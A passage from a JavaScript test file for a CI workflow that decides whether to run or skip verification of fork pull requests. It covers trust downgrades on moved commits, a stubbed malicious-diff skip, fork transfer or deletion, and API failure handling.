          .filter((l) => l.startsWith('POST ') || l.startsWith('PATCH '));
        return { ...r, writes };
      };

      // R1-1: moved head or unset authorized OID downgrades to external controls.
      screenReply = '{"risk":"clear"}';
      const movedClear = await runResolve({ STUB_LIVE_OID: MOVED_OID });
      expect(movedClear.status, movedClear.stderr).toBe(0);
      expect(movedClear.outputs.decision).toBe('run');
      expect(movedClear.outputs.effective_trust).toBe('external');
      expect(movedClear.outputs.head_oid).toBe(MOVED_OID);
      expect(screenRequests).toBe(1);

      const missingOid = await runResolve({ SPONSORED_OID: '' });
      expect(missingOid.status, missingOid.stderr).toBe(0);
      expect(missingOid.outputs.effective_trust).toBe('external');
      expect(screenRequests).toBe(2);

      // Moved head with malicious diff -> risk screen refuses before checkout.
      const movedBad = await runResolve({
        STUB_LIVE_OID: MOVED_OID,
        STUB_MALICIOUS_DIFF: '1',
      });
      expect(movedBad.status, movedBad.stderr).toBe(0);
      expect(movedBad.outputs.decision).toBe('skip');
      expect(movedBad.outputs.verdict).toBe('skipped');
      expect(movedBad.outputs.effective_trust).toBe('external');
      expect(movedBad.outputs.skip_reason).toContain('npm lifecycle');
      expect((await runPublish(movedBad, 'success')).writes).toEqual([]);

      // Manual external /verify pin stays hard-skip on moved head.
      const extMoved = await runResolve({
        VERIFY_TRUST: 'external',
        AUTOMATIC_FORK_ROUND: 'false',
        SPONSORED_OID: AUTH_OID,
        STUB_LIVE_OID: MOVED_OID,
      });
      expect(extMoved.outputs.decision).toBe('skip');
      expect(extMoved.outputs.verdict).toBe('skipped');

      // Fork transferred or deleted while queued -> silent real skip.
      for (const [label, env] of [
        ['org transfer', { STUB_LIVE_TYPE: 'Organization' }],
        [
          'user transfer',
          { STUB_LIVE_OWNER: 'other', STUB_LIVE_REPO: 'other/qwen-code' },
        ],
        ['deleted fork (head.repo=null)', { STUB_LIVE_HEAD_DELETED: '1' }],
      ]) {
        const skipped = await runResolve(env);
        expect(skipped.status, label).toBe(0);
        expect(skipped.outputs.decision, label).toBe('skip');
        expect(skipped.outputs.verdict, label).toBe('skipped');
        expect(skipped.outputs.head_oid, label).toBeUndefined();
        expect((await runPublish(skipped, 'success')).writes, label).toEqual(
          [],
        );
      }

      // API error / empty `{}` / HTML -> infra failure (exit 1, posts notice).
      for (const [label, env] of [
        ['API error', { STUB_LIVE_HEAD_FAIL: '1' }],
        ['empty {} proxy response', { STUB_LIVE_HEAD_EMPTY_OBJ: '1' }],
        ['non-JSON HTML', { STUB_LIVE_HEAD_HTML: '1' }],
      ]) {
        const failed = await runResolve(env);
        expect(failed.status, label).toBe(1);
        expect(failed.outputs.decision, label).toBe('skip');
        expect(failed.outputs.verdict, label).toBeUndefined();
        expect(
          (await runPublish(failed, 'failure')).writes.length,
          label,
        ).toBeGreaterThan(0);
      }
    } finally {
      await new Promise((resolve) => server.close(resolve));
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
